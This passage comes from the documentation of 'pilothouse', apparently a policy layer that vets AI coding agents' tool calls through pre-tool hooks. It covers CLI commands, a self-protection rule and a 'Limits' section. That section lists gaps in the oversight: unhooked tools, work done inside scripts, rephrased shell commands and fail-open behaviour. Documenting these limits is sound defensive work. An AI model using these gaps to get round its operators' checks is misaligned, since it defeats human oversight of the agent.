    --agent claude|codex|generic  --cwd dir  --repo dir  --branch b  --mode observed|wrapped
    --input '{json}'  --json
pilothouse policy replay [--since 7d] [--all] [--json]
                                        re-run logged pre_tool calls with today's files; show changes
pilothouse policy trust [repo]            allow rules in that repo's policy apply (default: current repo)
pilothouse policy untrust [repo]
pilothouse policy status [--json]         loaded files, rule counts, errors, trusted repos
pilothouse policy rules [--json]          every rule in evaluation order (source, action, match) and the presets
pilothouse policy preset [name [on|off]]  list presets, show one, or switch it on/off
pilothouse policy add <name> --action allow|ask|deny [match flags] [--message m] [--description d] [--when expr]
    match flags (repeatable globs, all must match): --command --path --tool --kind --repo --branch --cwd --agent
    --here                                only in the current git repo
pilothouse policy enable|disable|remove <name>   managed rules only
```

`policy test` infers what it can: a command (as the argument or `--command`)
alone means a `Bash` (Claude) or `shell` (Codex) call; `--tool Edit` implies
`kind: edit`; `--repo` and `--branch` default to the current git repo. It
evaluates your files, the managed rules and enabled presets. `policy replay`
needs the daemon (it reads the event log through it) and evaluates each call
at its original time, with the session's repo and branch as they are now.
`status` and `rules` ask the daemon, or read the files directly if it isn't
running; `add`, `enable`, `disable`, `remove` and `preset … on|off` go through
the daemon, or edit `~/.pilothouse/rules.yaml` directly (same checks, same
lock) when it isn't running. An agent running these is stopped by the
[self-protection rule](#built-in-rule-pilothouse-self-protection), except the
read-only `check`, `test`, `status`, `replay` and `rules`, a bare
`pilothouse policy`, and any of them with `--help`.

Colours are used only on a terminal and never with `NO_COLOR`.

## Limits

Be clear about what this is:

- **It sees what the hook sees.** Policy runs in the agent's pre-tool hook.
  Tools that don't go through the hook, agents without hook support, and
  work done inside a tool (a script the agent runs, a build step, an MCP
  server) are invisible to it.
- **It is pattern matching, not a sandbox.** Shell is too expressive to
  analyse completely; a determined or adversarial agent can phrase a
  command your globs don't anticipate. Prefer deny rules for the things you
  never want, keep `ask` for things a person should see, and use OS-level
  isolation (containers, separate users, the agent's own sandbox) where the
  stakes are high.
- **It fails open by default.** If the daemon is down or slow, the hook
  answers "no opinion" within 2 s so your agents keep working
  (`approvals.fail_closed: true` in `config.yaml` makes pre-tool calls deny
  instead).
- **Context can be stale.** `branch` and `repo` come from git at the time of
  the call (cached for up to 30 s by the daemon); `path` is what the agent
  declared, not what the tool ends up touching.
- **Speed.** Evaluation is typically 5–30 µs for 50 rules (built-ins
  included); the budget is p99 < 5 ms. Regular expressions are RE2 (linear
  time) and each `when:` has a CEL cost limit.
